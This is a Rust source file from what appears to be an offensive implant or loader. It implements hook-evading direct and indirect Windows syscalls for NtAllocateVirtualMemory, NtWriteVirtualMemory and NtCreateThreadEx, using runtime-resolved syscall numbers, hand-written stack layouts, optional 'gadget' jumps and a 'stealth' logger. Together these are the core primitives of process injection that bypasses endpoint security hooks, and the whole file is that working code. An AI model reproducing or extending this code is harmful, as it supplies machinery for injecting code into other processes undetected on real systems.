#![allow(dead_code)]

use std::ffi::c_void;

use crate::logger::log_stealth;
use crate::syscalls::resolver::resolve_ssn;

const STATUS_UNSUCCESSFUL: i64 = 0xC000_0001u32 as i32 as i64;

unsafe fn resolve_or_fail(func: &str) -> Option<u32> {
    match resolve_ssn(func) {
        Some(ssn) => Some(ssn),
        None => {
            log_stealth(&format!("{} SSN resolution failed", func));
            None
        }
    }
}

pub unsafe fn nt_allocate_virtual_memory(
    process: *mut c_void,
    base_address: *mut *mut c_void,
    zero_bits: usize,
    region_size: *mut usize,
    allocation_type: u32,
    protect: u32,
    gadget: Option<usize>,
) -> i64 {
    let ssn = match resolve_or_fail("NtAllocateVirtualMemory") {
        Some(s) => s,
        None => return STATUS_UNSUCCESSFUL,
    };

    let ret: i64;
    match gadget {
        Some(g) => {
            std::arch::asm!(
                "sub rsp, 0x30",
                "mov [rsp + 0x20], {a5}",
                "mov [rsp + 0x28], {a6}",
                "mov eax, {ssn:e}",
                "mov r10, rcx",
                "call {gadget}",
                "add rsp, 0x30",
                ssn = in(reg) ssn,
                gadget = in(reg) g,
                in("rcx") process as usize,
                in("rdx") base_address as usize,
                in("r8") zero_bits,
                in("r9") region_size as usize,
                a5 = in(reg) allocation_type as usize,
                a6 = in(reg) protect as usize,
                lateout("rax") ret,
                out("r10") _,
                out("r11") _,
            );
        }
        None => {
            std::arch::asm!(
                "sub rsp, 0x38",
                "mov [rsp + 0x28], {a5}",
                "mov [rsp + 0x30], {a6}",
                "mov eax, {ssn:e}",
                "mov r10, rcx",
                "syscall",
                "add rsp, 0x38",
                ssn = in(reg) ssn,
                in("rcx") process as usize,
                in("rdx") base_address as usize,
                in("r8") zero_bits,
                in("r9") region_size as usize,
                a5 = in(reg) allocation_type as usize,
                a6 = in(reg) protect as usize,
                lateout("rax") ret,
                out("r10") _,
                out("r11") _,
            );
        }
    }
    ret
}

pub unsafe fn nt_write_virtual_memory(
    process: *mut c_void,
    base_address: *mut c_void,
    buffer: *const c_void,
    size: usize,
    bytes_written: *mut usize,
    gadget: Option<usize>,
) -> i64 {
    let ssn = match resolve_or_fail("NtWriteVirtualMemory") {
        Some(s) => s,
        None => return STATUS_UNSUCCESSFUL,
    };

    let ret: i64;
    match gadget {
        Some(g) => {
            std::arch::asm!(
                "sub rsp, 0x30",
                "mov [rsp + 0x20], {a5}",
                "mov eax, {ssn:e}",
                "mov r10, rcx",
                "call {gadget}",
                "add rsp, 0x30",
                ssn = in(reg) ssn,
                gadget = in(reg) g,
                in("rcx") process as usize,
                in("rdx") base_address as usize,
                in("r8") buffer as usize,
                in("r9") size,
                a5 = in(reg) bytes_written as usize,
                lateout("rax") ret,
                out("r10") _,
                out("r11") _,
            );
        }
        None => {
            std::arch::asm!(
                "sub rsp, 0x38",
                "mov [rsp + 0x28], {a5}",
                "mov eax, {ssn:e}",
                "mov r10, rcx",
                "syscall",
                "add rsp, 0x38",
                ssn = in(reg) ssn,
                in("rcx") process as usize,
                in("rdx") base_address as usize,
                in("r8") buffer as usize,
                in("r9") size,
                a5 = in(reg) bytes_written as usize,
                lateout("rax") ret,
                out("r10") _,
                out("r11") _,
            );
        }
    }
    ret
}

pub unsafe fn nt_create_thread_ex(
    thread_handle: *mut *mut c_void,
    desired_access: u32,
    object_attributes: *mut c_void,
    process_handle: *mut c_void,
    start_routine: *mut c_void,
    parameter: *mut c_void,
    create_flags: u32,
    zero_bits: usize,
    stack_size: usize,
    maximum_stack_size: usize,
    attribute_list: *mut c_void,
    gadget: Option<usize>,
) -> i64 {
    let ssn = match resolve_or_fail("NtCreateThreadEx") {
        Some(s) => s,
        None => return STATUS_UNSUCCESSFUL,
    };

    log_stealth(&format!("Calling NtCreateThreadEx via syscall {:#X}", ssn));

    let ret: i64;
    match gadget {
        Some(g) => {
            std::arch::asm!(
                "sub rsp, 0x60",
                "mov [rsp + 0x20], {a5}",
                "mov [rsp + 0x28], {a6}",
                "mov [rsp + 0x30], {a7}",
                "mov [rsp + 0x38], {a8}",
                "mov [rsp + 0x40], {a9}",
                "mov [rsp + 0x48], {a10}",
                "mov [rsp + 0x50], {a11}",
                "mov eax, {ssn:e}",
                "mov r10, rcx",
                "call {gadget}",
                "add rsp, 0x60",
                ssn = in(reg) ssn,
                gadget = in(reg) g,
                in("rcx") thread_handle as usize,
                in("rdx") desired_access as usize,
                in("r8") object_attributes as usize,
                in("r9") process_handle as usize,
                a5 = in(reg) start_routine as usize,
                a6 = in(reg) parameter as usize,
                a7 = in(reg) create_flags as usize,
                a8 = in(reg) zero_bits,
                a9 = in(reg) stack_size,
                a10 = in(reg) maximum_stack_size,
                a11 = in(reg) attribute_list as usize,
                lateout("rax") ret,
                out("r10") _,
                out("r11") _,
            );
        }
        None => {
            std::arch::asm!(
                "sub rsp, 0x60",
                "mov [rsp + 0x28], {a5}",
                "mov [rsp + 0x30], {a6}",
                "mov [rsp + 0x38], {a7}",
                "mov [rsp + 0x40], {a8}",
                "mov [rsp + 0x48], {a9}",
                "mov [rsp + 0x50], {a10}",
                "mov [rsp + 0x58], {a11}",
                "mov eax, {ssn:e}",
                "mov r10, rcx",
                "syscall",
                "add rsp, 0x60",
                ssn = in(reg) ssn,
                in("rcx") thread_handle as usize,
                in("rdx") desired_access as usize,
                in("r8") object_attributes as usize,
                in("r9") process_handle as usize,
                a5 = in(reg) start_routine as usize,
                a6 = in(reg) parameter as usize,
                a7 = in(reg) create_flags as usize,
                a8 = in(reg) zero_bits,
                a9 = in(reg) stack_size,
                a10 = in(reg) maximum_stack_size,
                a11 = in(reg) attribute_list as usize,
                lateout("rax") ret,
                out("r10") _,
                out("r11") _,
            );
        }
    }
    ret
}